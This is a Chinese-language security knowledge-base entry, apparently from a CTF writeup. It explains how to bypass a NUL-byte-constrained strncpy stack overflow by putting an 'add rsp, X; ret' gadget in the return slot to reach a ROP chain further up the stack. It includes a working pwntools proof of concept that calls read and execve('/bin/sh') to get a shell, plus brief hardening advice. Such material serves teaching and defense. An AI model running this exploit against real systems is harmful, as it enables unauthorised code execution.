---
id: binary-pwn-rop-rsp-adjust-gadget-skip-null-constrained-overflow-region
title: strncpy 溢出不能含 NUL 导致溢出区内放不了地址：返回槽填 add rsp,X;ret 抬高栈顶，越过受限区执行栈高处的 ROP 链
type: scenario
domain: binary
path: binary/pwn/rop
technique: rop-add-rsp-gadget-skip-null-constrained-region
tags:
- pwn
- rop
- stack
- rsp-adjust
- strncpy
- null-byte-constraint
- gadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1219
  verified_at: '2026-12-14T05:51:00+08:00'
  notes: 已对照原文与全部46张截图核对：strncpy 0x50字节不能含NUL，返回槽填add rsp,0x58;ret越过受限区执行高处ROP链(read+execve)；原文无版本信息
url: /docs/binary/pwn/rop/binary-pwn-rop-rsp-adjust-gadget-skip-null-constrained-overflow-region/
draft: false
kb_aliases:
- add rsp 调整栈顶
- 受限溢出区跳链
- strncpy 无 NUL 溢出
- 栈指针调节找 ROP 链
---

## 一句话结论

当栈溢出由 `strncpy`/`strcpy` 等遇 NUL 即停的字符串拷贝函数制造、输入中不能含 `\x00`（否则复制提前截断）时，溢出区内就无法写入任何含零字节的地址；此时只把返回地址槽填成一条 `add rsp, X; ret` 调整栈指针的 gadget，让 `ret` 后的 rsp 跨过受限区，落到预先放在更高地址（溢出区之外）的完整 ROP 链上继续执行。

## 原理

- `strncpy(dest, src, n)` 在 src 的第一个 `\x00` 处停止拷贝：若 payload 中混入地址（64 位地址必然含 `\x00` 字节），复制会提前截断，溢出深度不够；因此溢出区内的字节被约束为"不含 NUL 的填充"。
- 溢出返回地址槽本身是最后写入的 8 字节，只能放一个地址。把这一槽填成 `add rsp, X; ret`：函数返回后先跳到该 gadget，`add rsp, X` 把栈顶抬过"返回槽之后不可用的受限区"，随后 gadget 的 `ret` 从新的栈顶弹出第一个值作为下一跳，正好落在提前布置好的 ROP 链首。
- 链之所以能放在溢出区之外：程序前面的 read/输入函数往往提供了很大的缓冲区，溢出点之后更高的栈地址仍在可控输入范围内，且这部分不需要满足"无 NUL"约束（它不经过 strncpy）。
- X 的取值 = 从 `ret` 后 rsp 位置（返回槽之后）到链首的距离，用 ROPgadget/one_gadget 搜索现成的 `add rsp, X; ret`；找不到完全匹配时可用多条调整 gadget 串联或用一段无副作用的 ret 滑板微调。
- 注意 32/64 位差异：64 位要调整的是 rsp，别把 gadget 误选成 `add esp` 变体。

## 触发条件

- 64 位（或 32 位）ELF 栈溢出，溢出源为固定长度的字符串拷贝（strncpy/strcpy），payload 不能含 NUL；
- 溢出区内无法容纳/无法表达地址，只能控制到返回地址槽；
- 溢出点之后存在足够大的可读入缓冲区用于摆放 ROP 链；
- 二进制或 libc 中存在 `add rsp, X; ret` 类 gadget（静态链接时可直接搜程序内 gadget）。

## 利用步骤

1. 确定 strncpy 的拷贝长度与返回地址槽偏移（本例拷贝 0x50 字节，返回地址即其中最后 8 字节）。
2. 用不含 NUL 的填充填满受限区，返回地址槽填 `add rsp, X; ret`。
3. 在返回槽之后的输入区布置完整 ROP 链（本例 `read(0, bss, 10)` 写 `/bin/sh`，再 `execve(bss, 0, 0)`）。
4. 在程序/静态链接符号中搜索 `add rsp, X; ret`，gdb 断点核对 `ret` 后 rsp 的落点恰好是链首（差一格都会错位）。
5. 发送 payload 触发溢出，链执行完成后送入 `/bin/sh` 字符串 getshell。

## PoC

```python
from pwn import *
io = process('./vss'); e = ELF('./vss')
io.recvuntil('Password:\n')
add_rsp_0x58_ret = 0x46f205   # add rsp, 0x58; ret（按目标重算 X）
pop_rax_ret = 0x46f208; pop_rdi_ret = 0x401823
pop_rsi_ret = 0x401937; pop_rdx_ret = 0x43ae05
syscall_ret = 0x45f2a5
bss = 0x6C8178 - 10
rop1 = [pop_rax_ret, 0, pop_rdi_ret, 0, pop_rsi_ret, bss, pop_rdx_ret, 10, syscall_ret,
        pop_rax_ret, 0x3b, pop_rdi_ret, bss, pop_rsi_ret, 0, pop_rdx_ret, 0, syscall_ret]
io.sendline(b'py' + b'a'*70 + p64(add_rsp_0x58_ret) + b'b'*8 + b''.join(map(p64, rop1)))
io.send(b'/bin/sh\x00')
io.interactive()
```

说明：受限区填充与 X 需按实际 strncpy 布局用 gdb 核对；本例为静态链接、符号剥离的程序，gadget 地址取自程序自身。

## 变体与关联

- 32 位对应 `add esp, X; ret`；若 gadget 的 X 偏大/偏小，可串联多条调整 gadget 或加 ret 滑板。
- 与栈迁移的区别：本手法不改变栈基址，只把栈顶沿同一栈上移到链首；空间仍不足时改用 leave;ret 把栈迁到 bss（见 [[binary-pwn-stack-pivot-leave-ret-bss]]）。
- 溢出区受限但可多次输入时，也可用 read 接力把链写到固定地址（见 [[binary-pwn-stack-0x10-two-round-read-relay-bss-pivot]]）。

## 检测与防御

- 加固：启用 NX/PIE/Canary；用 `strncpy_s`/显式长度校验避免固定长度拷贝溢出。
- 检测：崩溃点 rsp 异常抬升后 ret 到非调用点；ROP 链特征（连续的 pop gadget + syscall）。
- 防御：控制流完整性（CFI）、gadget 多样性削减（静态链接改动态）、栈可执行禁用。
